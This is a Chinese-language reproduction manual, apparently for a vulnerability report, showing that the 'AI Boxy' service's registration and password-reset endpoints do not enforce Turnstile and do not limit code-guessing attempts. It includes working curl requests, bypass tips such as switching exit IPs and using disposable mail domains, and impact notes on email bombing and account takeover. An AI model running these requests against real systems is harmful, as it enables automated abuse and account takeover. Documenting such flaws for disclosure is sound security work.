# AI Boxy 注册/找回密码人机校验缺失（复现手册）

## 0. 前置条件
- 目标 `https://<TARGET>` 可达（Cloudflare 前置）；curl 全程 `--noproxy '*'` 直连，走 mitm 代理会被干扰/改写（最常见假阴性来源）。
- 一个**自控可收信邮箱**（一次性邮箱可用，实测 mail.tm 的 fldubai.com 可收信）。
- 零账号 / 零 Cookie / 零 Turnstile token。

## 1. 注册侧：Turnstile 未强制 → 真实建号
```bash
H=https://<TARGET>
curl -sS -k --noproxy '*' -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36' \
  -H 'Content-Type: application/json' \
  -d '{"email":"probe11@example.com","password":"Abcd1234","locale":"en","turnstile_token":"x"}' \
  "$H/api/auth/registration/challenges/"
```
判据：`200 + {"code":0,"data":{"eligible":true,"challenge_id":"<43字符>","expires_in":600,"resend_after":60}}`。
`turnstile_token` 传 `"x"` 或 `""` 均 200 ⇒ **服务端完全不校验 Turnstile**。
邮箱收到 `noreply@mail.<主域>` 的 **6 位明文数字码**（subject "Verify your AI Boxy email"，正文 "Your AI Boxy verification code is 754582. It expires in 10 minutes."）。

```bash
curl -sS -k --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"challenge_id":"<challenge_id>","code":"754582"}' \
  "$H/api/auth/registration/verify/"
```
判据：`200 + code=0 + data.account.id + email_verified=true + csrf_token`，响应头
`Set-Cookie: __Host-ai_boxy_session=<43字符>; Path=/; Max-Age=604800; Secure; HttpOnly; SameSite=Lax`。
带该 Cookie `GET /api/auth/session/` → `200 + account + session_id` ⇒ 真实有效登录态。

## 2. 找回密码侧：同一缺陷 → reset_token
```bash
curl -sS -k --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"email":"<自控邮箱>","locale":"en"}' "$H/api/auth/password-reset/challenges/"
# → 200 code=0 + challenge_id（同样无 Turnstile 参数）
```
收 6 位明文码后：
```bash
curl -sS -k --noproxy '*' -H 'Content-Type: application/json' \
  -d '{"challenge_id":"<...>","code":"526921"}' "$H/api/auth/password-reset/verify/"
```
判据：`200 + {"code":0,"data":{"reset_token":"<43字符>","expires_in":600}}`。
**边界**：本次只验证到「零人机校验可自主取得 reset_token」，未执行 complete 改密步骤 —— 不要宣称已改密/已接管。

## 3. verify 侧无尝试上限
同一 challenge 连发 16 个错码（间隔约 1.2s）：
```
16/16 HTTP 200 {"code":532,"message":"验证信息无效或已过期。"}
```
无 429、无账号/challenge 锁定、challenge 不作废 ⇒ 6 位码（1e6 空间）存在**无上限在线尝试面**。

## 4. 其他判据
- **登录口无用户枚举**：不存在用户与真实用户均 `200 {"code":530,"message":"邮箱或密码不正确。"}`，content-length 均 52，逐字节同形。
- **CSRF 绑定缺失**：registration/password-reset 的 challenges 与 verify、sessions 等状态变更接口，在无 Cookie、无 CSRF token、任意 Origin 下均正常受理；csrf_token 只在 verify 成功后才下发。
- **challenge 发放限速按源 IP**：同 IP 连续 2 发返回 `200 {"code":533,"message":"请求过于频繁，请稍后再试。"}`，约 60s 恢复；换出口即绕。
- **字段名严格**：缺 code → `513「请求参数不完整」`；传 `verification_code` → 同样 513；必须是 `challenge_id` + `code`。
- challenge_id / reset_token 均为 43 字符 base64url（约 32 字节随机），不可猜，只能靠验证码本身。

## 5. 影响
1. 零人机校验批量自动化注册/账号生命周期验证（刷注册）。
2. 对被验证邮箱发起验证码邮件轰炸（challenge 限速按 IP，换源即绕）。
3. 在掌握目标邮箱验证码（钓鱼/邮箱接管）时，走完整 `reset_token → complete` 改密链路接管账号。
4. 6 位码无 verify 侧尝试上限，叠加邮件码明文下发，构成理论上的凭据强度验证面（本次未枚举命中）。

## 6. 失败常见原因
1. 走 mitm 代理 → Cloudflare 干扰/响应改写，先 `--noproxy '*'`。
2. 一次性邮箱域被目标黑名单 → 换可用域（实测 fldubai.com 可用）。
3. 同 IP 连发 → `code=533` 60s 限速，等待或换出口。
4. 字段名写错（如 `verification_code`）→ 513「请求参数不完整」。
5. 用 `example.com` 等保留域 → 收不到邮件，必须用自控可收邮箱。
6. 以为需要先过 Turnstile → 不需要，空串/任意字符串即可。